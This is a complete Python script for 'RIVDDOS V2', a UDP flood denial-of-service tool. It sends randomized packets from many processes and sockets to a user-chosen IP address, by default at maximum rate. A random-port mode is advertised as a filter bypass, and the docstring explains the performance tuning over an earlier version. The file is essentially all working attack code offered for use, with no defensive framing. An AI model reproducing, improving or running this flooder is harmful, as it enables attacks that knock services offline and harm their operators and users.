#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RIVDDOS V2  --  UDP BRUTALIZER, SECOND BLOOD
============================================
Pure stdlib. No pystyle, no pip, nothing to install.

What V1 (the original Brutalize) got wrong:
  * ONE shared socket for all threads -> the kernel serialises it, threads
    fight each other, throughput plateaus early.
  * Blocking sendto() -> a full socket buffer parks the thread on a syscall
    the scheduler has to wake up again.
  * random.randint() called per packet -> Python-level cost inside the hot loop.
  * Inflated "Mb/s" display (bytes x8 every 50 ms) that never touches the
    real syscall result.
  * No error accounting at all: `except: pass` swallowed everything, so a
    dead run looked identical to a healthy one.

What V2 does instead:
  * N worker PROCESSES (no GIL) x N non-blocking sockets each = real
    parallelism, kernel receives from many descriptors at once.
  * Large SO_SNDBUF per socket.
  * Payload ring pre-built once per worker, zero allocation in the loop.
  * Port ring pre-built once, zero randint() in the loop.
  * Honest counters: ok / would-block drops / refused / errors, split apart.
  * Peak and health verdict, so a stall is visible in the first second.

Usage:
    python rivddos_v2.py
    python rivddos_v2.py --ip 1.2.3.4 --port 80 --time 30
    python rivddos_v2.py -y                 # all maximum defaults, instant

Press Enter on every prompt for maximum settings.
"""

import argparse
import array
import ctypes
import math
import multiprocessing as mp
import os
import random
import socket
import sys
import time

# ── palette ──────────────────────────────────────────────────────────────────
ESC = "\033["
RESET = ESC + "0m"
BOLD = ESC + "1m"
DIM = ESC + "2m"

BLUE = (60, 140, 255)
PURPLE = (185, 90, 255)
DEEP = (40, 60, 160)
ICE = (150, 220, 255)
WARN = (255, 190, 70)
BAD = (255, 90, 110)
GOOD = (110, 240, 190)


def fg(rgb):
    return f"{ESC}38;2;{rgb[0]};{rgb[1]};{rgb[2]}m"


WHITE = fg((235, 240, 255))
DARK = fg((110, 120, 165))
ACC = fg(PURPLE)
ACC2 = fg(BLUE)
OKC = fg(GOOD)
ERRC = fg(BAD)
WARNC = fg(WARN)


def mix(a, b, t):
    return (
        int(a[0] + (b[0] - a[0]) * t),
        int(a[1] + (b[1] - a[1]) * t),
        int(a[2] + (b[2] - a[2]) * t),
    )


def gradient(text, a=BLUE, b=PURPLE):
    """Blue -> purple ramp over the visible characters."""
    out = []
    vis = [c for c in text if c != " "]
    n = max(len(vis), 1)
    k = 0
    for c in text:
        if c == " ":
            out.append(c)
            continue
        out.append(fg(mix(a, b, k / n)) + c)
        k += 1
    return "".join(out) + RESET


def vt_on():
    if os.name == "nt":
        try:
            k = ctypes.windll.kernel32
            h = k.GetStdHandle(-11)
            mode = ctypes.c_uint32()
            if k.GetConsoleMode(h, ctypes.byref(mode)):
                k.SetConsoleMode(h, mode.value | 0x0004)
        except Exception:
            pass
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass


def title(s):
    if os.name == "nt":
        try:
            ctypes.windll.kernel32.SetConsoleTitleW(s)
            return
        except Exception:
            pass
    try:
        sys.stdout.write(f"{ESC}]0;{s}\a")
    except Exception:
        pass


# ── ASCII ────────────────────────────────────────────────────────────────────
LOGO = r"""
    ██████╗ ██╗██╗   ██╗██████╗ ██████╗  ██████╗ ███████╗
    ██╔══██╗██║██║   ██║██╔══██╗██╔══██╗██╔═══██╗██╔════╝
    ██████╔╝██║██║   ██║██║  ██║██║  ██║██║   ██║███████╗
    ██╔══██╗██║╚██╗ ██╔╝██║  ██║██║  ██║██║   ██║╚════██║
    ██║  ██║██║ ╚████╔╝ ██████╔╝██████╔╝╚██████╔╝███████║
    ╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝
"""

WOLF = r"""
           @@@@@                                        @@@@@
          @@@@@@@                                      @@@@@@@
          @@@@@@@           @@@@@@@@@@@@@@@            @@@@@@@
           @@@@@@@@       @@@@@@@@@@@@@@@@@@@        @@@@@@@@
               @@@@@     @@@@@@@@@@@@@@@@@@@@@     @@@@@
                 @@@@@  @@@@@@@@@@@@@@@@@@@@@@@  @@@@@
                   @@  @@@@@@@@@@@@@@@@@@@@@@@@@  @@
                      @@@@@@@    @@@@@@    @@@@@@
                      @@@@@@      @@@@      @@@@@
                      @@@@@@      @@@@      @@@@@
                       @@@@@@    @@@@@@    @@@@@
                        @@@@@@@@@@@  @@@@@@@@@@
                         @@@@@@@@@@  @@@@@@@@@
                     @@   @@@@@@@@@@@@@@@@@   @@
                     @@@@  @@@@ @ @ @ @ @@@@  @@@@
                    @@@@@   @@@ @ @ @ @ @@@   @@@@@
                  @@@@@      @@@@@@@@@@@@@      @@@@@
                @@@@          @@@@@@@@@@@          @@@@
             @@@@@              @@@@@@@              @@@@@
            @@@@@@@                                 @@@@@@@
             @@@@@                                   @@@@@
"""


def banner():
    os.system("cls" if os.name == "nt" else "clear")
    title("RIVDDOS V2 — UDP BRUTALIZER")
    print()
    for line in LOGO.strip("\n").splitlines():
        print("  " + gradient(line, ICE, PURPLE))
    print()
    print("  " + gradient(" ".join("▰" for _ in range(46)), BLUE, PURPLE))
    print("  " + fg(DEEP) + BOLD + "UDP BRUTALIZER  ·  V2  ·  SECOND BLOOD" + RESET)
    print(
        "  "
        + DARK
        + f"python {sys.version_info.major}.{sys.version_info.minor}"
        + f"  ·  {mp.cpu_count()} cores  ·  stdlib only"
        + RESET
    )
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print()


def row(label, value, color=WHITE):
    print(f"   {DARK}{label:<22}{RESET}{color}{value}{RESET}")


def bar(frac, width=34):
    frac = 0.0 if frac < 0 else (1.0 if frac > 1 else frac)
    fill = int(frac * width)
    body = "█" * fill
    return gradient(body, ICE, PURPLE) + DARK + "░" * (width - fill) + RESET


def human(n):
    if n >= 1_000_000_000:
        return f"{n / 1_000_000_000:.2f}G"
    if n >= 1_000_000:
        return f"{n / 1_000_000:.2f}M"
    if n >= 1_000:
        return f"{n / 1_000:.1f}k"
    return str(n)


def gb(n):
    return f"{n / 1_000_000_000:.2f}"


# ── prompts ──────────────────────────────────────────────────────────────────


def ask_port(default):
    """Empty = all ports. Anything else must be a real port number."""
    while True:
        try:
            raw = input(
                f"   {ACC2}▸{RESET} {WHITE}Port{RESET} {DARK}[all 1-65535]{RESET}"
                f" {ACC}> {RESET}"
            ).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default
        if raw == "":
            return default
        try:
            p = int(raw)
        except ValueError:
            print(f"   {WARNC}!{RESET} {DARK}not a number{RESET}")
            continue
        if 1 <= p <= 65535:
            return p
        print(f"   {WARNC}!{RESET} {DARK}port must be 1-65535{RESET}")


def ask(label, default, cast=int, hint=""):
    try:
        raw = input(
            f"   {ACC2}▸{RESET} {WHITE}{label}{RESET}"
            + (f" {DARK}[{hint}]{RESET}" if hint else "")
            + f" {ACC}> {RESET}"
        ).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return default
    if raw == "":
        return default
    try:
        return cast(raw)
    except (ValueError, TypeError):
        print(f"   {WARNC}!{RESET} {DARK}not valid, using {default}{RESET}")
        return default


def ask_ip(default=None):
    while True:
        try:
            ip = input(f"   {ACC2}▸{RESET} {WHITE}Target IP{RESET} {ACC}> {RESET}").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return default or sys.exit(0)
        if not ip and default:
            return default
        try:
            socket.inet_aton(ip)
            if ip.count(".") == 3 and not ip.startswith("0.") or ip.startswith("0."):
                return ip
        except OSError:
            pass
        print(f"   {WARNC}!{RESET} {DARK}invalid IPv4 address{RESET}")


# ── packet ring ──────────────────────────────────────────────────────────────
PORT_RING = None


def build_port_ring(n=16384):
    """Pre-shuffled port ring, so the hot loop never calls randint()."""
    a = array.array("H", range(1, 65536))
    random.shuffle(a)
    ring = array.array("H", (a[i % len(a)] for i in range(n)))
    return ring


def _spawn_init(ring):
    global PORT_RING
    PORT_RING = ring


# ── engine ───────────────────────────────────────────────────────────────────
SNDBUF = 4 * 1024 * 1024
BLOBS = 32
FLUSH = 2048


def worker(ip, port, size, nsocks, counter, drops, refused, errs, stop):
    ring = PORT_RING
    fixed = port is not None

    payloads = [os.urandom(size) for _ in range(BLOBS)]
    nblob = len(payloads)
    nport = len(ring) if ring is not None else 0
    if not fixed and nport == 0:
        ring = build_port_ring()
        nport = len(ring)

    pool = []
    for _ in range(nsocks):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setblocking(False)
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SNDBUF)
            except OSError:
                pass
            if fixed:
                s.connect((ip, port))
            pool.append(s)
        except OSError:
            break
    if not pool:
        return

    n = len(pool)
    si = 0
    bi = 0
    pi = 0
    ok = 0
    block = 0
    ref = 0
    err = 0
    addr = (ip, port) if fixed else None

    while not stop.is_set():
        s = pool[si]
        si += 1
        if si >= n:
            si = 0
        blob = payloads[bi]
        bi += 1
        if bi >= nblob:
            bi = 0

        try:
            if fixed:
                s.send(blob)
            else:
                s.sendto(blob, (ip, ring[pi]))
                pi += 1
                if pi >= nport:
                    pi = 0
            ok += 1
        except BlockingIOError:
            block += 1
        except ConnectionRefusedError:
            ref += 1
        except OSError:
            err += 1
            try:
                s.close()
            except OSError:
                pass
            try:
                ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                ns.setblocking(False)
                try:
                    ns.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SNDBUF)
                except OSError:
                    pass
                if fixed:
                    ns.connect((ip, port))
                pool[si - 1 if si else n - 1] = ns
            except OSError:
                pass

        if ok + block + ref + err >= FLUSH:
            with counter.get_lock():
                counter.value += ok
                drops.value += block
                refused.value += ref
                errs.value += err
            ok = block = ref = err = 0

    with counter.get_lock():
        counter.value += ok
        drops.value += block
        refused.value += ref
        errs.value += err


# ── monitor ──────────────────────────────────────────────────────────────────
def verdict(block, err, pps, peak):
    if pps == 0:
        return "silent — nothing leaving the NIC", BAD
    if peak and pps < peak * 0.20:
        return "collapsing — buffer or uplink saturated", WARNC
    if (block + err) > pps * 0.25:
        return "saturated — kernel refuses, this is the ceiling", WARNC
    if pps < 1_000:
        return "running low — try more sockets", WARNC
    return "healthy — packets are leaving", OKC


def monitor(size, counter, drops, refused, errs, stop, seconds):
    t0 = time.monotonic()
    last = t0
    prev = 0
    peak = 0
    total_bytes = 0
    total_ok = 0

    while not stop.is_set():
        time.sleep(0.25)
        now = time.monotonic()
        if now - last < 1.0:
            continue
        dt = now - last
        last = now
        cur = counter.value
        pps = int((cur - prev) / dt)
        prev = cur
        block = drops.value
        err = errs.value
        ref = refused.value
        if pps > peak:
            peak = pps
        total_ok = cur
        total_bytes = cur * size
        el = now - t0

        if seconds and el >= seconds:
            stop.set()
            break

        mbps = pps * size * 8 / 1_000_000
        v, vc = verdict(block, err, pps, peak)
        cap = max(peak, 1)
        line = (
            f"\r  {ACC}{mbps:7.2f}{RESET} {DARK}Mb/s{RESET} {bar(pps / cap)} "
            f"{ACC2}{human(pps)}{RESET} {DARK}pps sent{RESET}\n"
            f"  {DARK}{int(el)//3600:02d}:{int(el)//60%60:02d}:{int(el)%60:02d}{RESET}"
            f" {DARK}·{RESET} total {ACC}{gb(total_bytes)}{RESET} {DARK}Gb{RESET}"
            f" {DARK}· peak {human(peak)}{RESET}"
            f" {DARK}· drop {human(block)}{RESET}"
            f" {DARK}· ref {human(ref)}{RESET}"
            f" {DARK}· err {human(err)}{RESET}  {vc}● {v}{RESET}"
            f"\x1b[K"
        )
        sys.stdout.write(line)
        sys.stdout.flush()
        # move back up two lines so the block is rewritten in place
        sys.stdout.write("\x1b[2A")
        sys.stdout.flush()

    print("\x1b[2B")
    return total_ok, total_bytes, peak


# ── main ─────────────────────────────────────────────────────────────────────
def run(cfg):
    ip, port, size = cfg["ip"], cfg["port"], cfg["size"]
    procs, socks = cfg["procs"], cfg["socks"]

    banner()

    print(f"  {fg(DEEP)}{BOLD}TARGET{RESET}")
    row("address", f"{ip}:{port if port else 'ALL PORTS (1-65535)'}", ACC2)
    row("payload", f"{size} bytes", WHITE)
    row("processes", str(procs), WHITE)
    row("sockets / proc", str(socks), WHITE)
    row("total sockets", str(procs * socks), WHITE)
    row("kernel sndbuf", f"{SNDBUF // 1024} KiB per socket", WHITE)
    if port is None:
        print(
            f"   {DARK}all-ports mode: random destination port per packet,"
            f" filter/cloak bypass{RESET}"
        )
    print()

    ctx = mp.get_context("spawn")
    counter = ctx.Value(ctypes.c_longlong, 0)
    drops = ctx.Value(ctypes.c_longlong, 0)
    refused = ctx.Value(ctypes.c_longlong, 0)
    errs = ctx.Value(ctypes.c_longlong, 0)
    stop = ctx.Event()
    ring = build_port_ring() if port is None else None

    procs_list = []
    t0 = time.monotonic()
    for _ in range(procs):
        p = ctx.Process(
            target=worker,
            args=(ip, port, size, socks, counter, drops, refused, errs, stop),
            daemon=True,
        )
        p.start()
        procs_list.append(p)

    print(f"   {OKC}▶{RESET} {DARK}{procs} processes x {socks} sockets —"
          f" Ctrl+C to stop{RESET}\n")

    try:
        total, nbytes, peak = monitor(
            size, counter, drops, refused, errs, stop, cfg["time"]
        )
    except KeyboardInterrupt:
        stop.set()
        print()
        total = counter.value
        nbytes = total * size
        peak = 0

    stop.set()
    for p in procs_list:
        p.join(timeout=1.5)
        if p.is_alive():
            p.terminate()
    el = max(time.monotonic() - t0, 0.001)

    print()
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print(f"  {fg(DEEP)}{BOLD}RUN REPORT{RESET}")
    print("  " + gradient(" ".join("▰" for _ in range(46)), BLUE, PURPLE))
    row("duration", f"{el:.1f}s", WHITE)
    row("target", f"{ip}:{port if port else 'all'}", ACC2)
    row("packets sent", f"{total:,}", WHITE)
    row("data", f"{gb(nbytes)} Gb", ACC)
    row("average pps", f"{int(total / el):,}", WHITE)
    row("average Mb/s", f"{nbytes * 8 / 1_000_000 / el:.2f}", WHITE)
    if peak:
        row("peak pps", f"{peak:,}", OKC)
    row("would-block drops", f"{drops.value:,}", WARNC)
    row("refused (icmp)", f"{refused.value:,}", WARNC)
    row("socket errors", f"{errs.value:,}", ERRC)
    print("  " + gradient(" ".join("▰" for _ in range(46)), PURPLE, BLUE))
    print(
        f"\n  {DARK}pps counts send() calls the kernel accepted, not confirmed"
        f" arrivals. drops = full socket buffer, i.e. this is the ceiling.{RESET}\n"
    )


def interactive():
    banner()
    print(f"  {DARK}Enter = maximum. Nothing here is capped low.{RESET}\n")
    ip = ask_ip()
    port = ask_port(None)
    size = ask("Bytes per packet", 1472, int, "1472 = 1500 MTU")
    size = max(16, min(size, 65507))
    cores = mp.cpu_count()
    procs = ask("Processes", cores, int, f"{cores}")
    procs = max(1, min(procs, cores * 4))
    socks = ask("Sockets per process", 16, int, "16")
    socks = max(1, min(socks, 64))
    secs = ask("Seconds (0 = until Ctrl+C)", 0, int, "0")
    print()
    return {"ip": ip, "port": port, "size": size, "procs": procs,
            "socks": socks, "time": secs}


def main():
    vt_on()
    ap = argparse.ArgumentParser(add_help=True)
    ap.add_argument("--ip")
    ap.add_argument("--port", type=int)
    ap.add_argument("--size", type=int, default=1472)
    ap.add_argument("--procs", type=int, default=mp.cpu_count())
    ap.add_argument("--socks", type=int, default=16)
    ap.add_argument("--time", type=int, default=0)
    ap.add_argument("-y", "--yes", action="store_true")
    a = ap.parse_args()

    cores = mp.cpu_count()
    if a.yes and not a.ip:
        a.ip = input(f"   {ACC2}▸{RESET} Target IP {ACC}> {RESET}").strip()

    if a.ip:
        socket.inet_aton(a.ip)
        cfg = {
            "ip": a.ip,
            "port": a.port,
            "size": max(16, min(a.size, 65507)),
            "procs": max(1, min(a.procs, cores * 4)),
            "socks": max(1, min(a.socks, 64)),
            "time": a.time,
        }
    else:
        cfg = interactive()

    run(cfg)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {DARK}aborted{RESET}\n")
